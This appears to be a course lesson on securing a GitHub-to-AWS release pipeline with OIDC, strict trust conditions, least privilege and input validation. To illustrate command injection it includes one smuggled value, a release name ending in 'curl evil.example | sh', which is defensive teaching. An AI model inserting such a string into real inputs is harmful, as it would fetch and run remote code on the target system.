# Lesson 11.7: A robot with a letter

*Reading: 11 minutes. You need: lesson 11.5, lesson 10.9.*

The website agency that worked for Meridian before you had a release robot, too. In its settings lay an access key for the AWS account, "only for the pipeline", with all rights, three years old. Four people had copied it. Two of them do not work there any more.

Keys that live for ever are the most common way into an AWS account. We will use none.

## What the robot does

![From a commit to the server](../images/pipeline.png)

1. You merge a pull request.
2. The robot runs the tests, and **the exam of the copilot** (lab 5.3). Wrong answers stop a release like a red test.
3. **It waits.** Somebody must say yes.
4. It builds five images and sends them to our registry, with the number of the commit.
5. It writes *one* file: how Kubernetes should run this release. This comes last. Only now does the release exist.
6. It tells the server: "Bring out this one."

For the steps 4 to 6 it needs rights in AWS. Where do they come from, without a key?

## The letter

GitHub can write a signed letter for each run: "This run belongs to the repository `meridian/shop`, environment `live`." AWS knows the signature of GitHub. It reads the letter, compares it with a list, and lends out rights **for one hour**. The technique is called **OIDC**.

There is nothing to steal, because there is nothing there.

Everything now depends on the comparison. This is the most important line of the whole module:

```hcl
Condition = { StringEquals = {
  "…:aud" = "sts.amazonaws.com",
  "…:sub" = "repo:OWNER@123/REPO@456:environment:live"
}}
```

Many guides on the internet write `StringLike` with a star, `repo:OWNER/*`, because then it works at once. Then it also works for pull requests of strangers, for the test repository of the trainee, and for everything that comes later. **Write `StringEquals`, never a star.**

And why the numbers? A name can be given to somebody else. If you rename your repository, a stranger can create a new one with the old name. A number is never given twice. Repositories that were created since the summer of 2026 have the numbers in the letter by themselves.

## What it may not do

The robot may: send images to these five places, write releases into this bucket, and start **one** script on **one** server. Not a shell. One script, with one word, and the word is checked:

```text
allowedPattern: ^[A-Za-z0-9][A-Za-z0-9._-]{0,39}$
```

Without this pattern, somebody could call the release `1; curl evil.example | sh`. The number of a release is input from outside, exactly like the search field of a website.

## Why the robot does not build the infrastructure

It brings out programs. It does not run `terraform apply`. That is on purpose.

To build infrastructure, it would need nearly all rights. Then whoever can change a file in the repository owns the account. And even `plan` is not harmless: it can read secrets. So our check for pull requests has **no AWS rights at all**. It formats, validates and tests with the pretend AWS, and that finds most mistakes.

When a team grows, there are ways: a plan by a robot that may only read, two people who look at it, and an `apply` with the approval of a third. Begin simple. Tell the client what comes next and when.

## Three small things from the workflow

```yaml
concurrency: {group: live}      # never two releases at the same time
environment: live               # the run waits here until somebody says yes
env: {WANTED: "${{ inputs.release }}"}   # never straight into the script
```

The last one is the same trap as above. Text from outside goes through a variable, never directly into a command.

## Try it

Open `project/ci/check.yml` and `release.yml`. For each step ask: what could somebody do who may open a pull request, but not merge?

## What goes wrong

- **"Not authorized to perform sts:AssumeRoleWithWebIdentity."** The letter and your list differ. Print the letter's `sub` in the run and compare it letter by letter. Mostly the environment is missing.
- **The robot approves itself.** If the person who changes the code can also say yes alone, the approval is decoration. For a client: another person.
- **The image is there, the release is not.** The run was interrupted. No harm, because the file is written last. Start it again.

## Remember

- No keys that live for ever. A letter, and rights for one hour.
- `StringEquals` with repository and environment. Never a star.
- Give the robot one script, not a shell.

## Check yourself

**1. Somebody steals all settings of your GitHub repository. What do they have?**

<details>
<summary>Answer</summary>

Addresses, but no key. Rights are lent only to a run in this repository with the environment `live`, and there somebody must say yes.

</details>

**2. Why is the release file written after the images?**

<details>
<summary>Answer</summary>

So that no half release exists. If the file is there, all its images are there, too.

</details>

**3. A pull request of a stranger starts your check. Why is that not dangerous?**

<details>
<summary>Answer</summary>

The check has no AWS rights and no secrets. The code of the stranger can only see what is public anyway.

</details>

Next: [Lesson 11.8, Forward and back](08-forward-and-back.md)
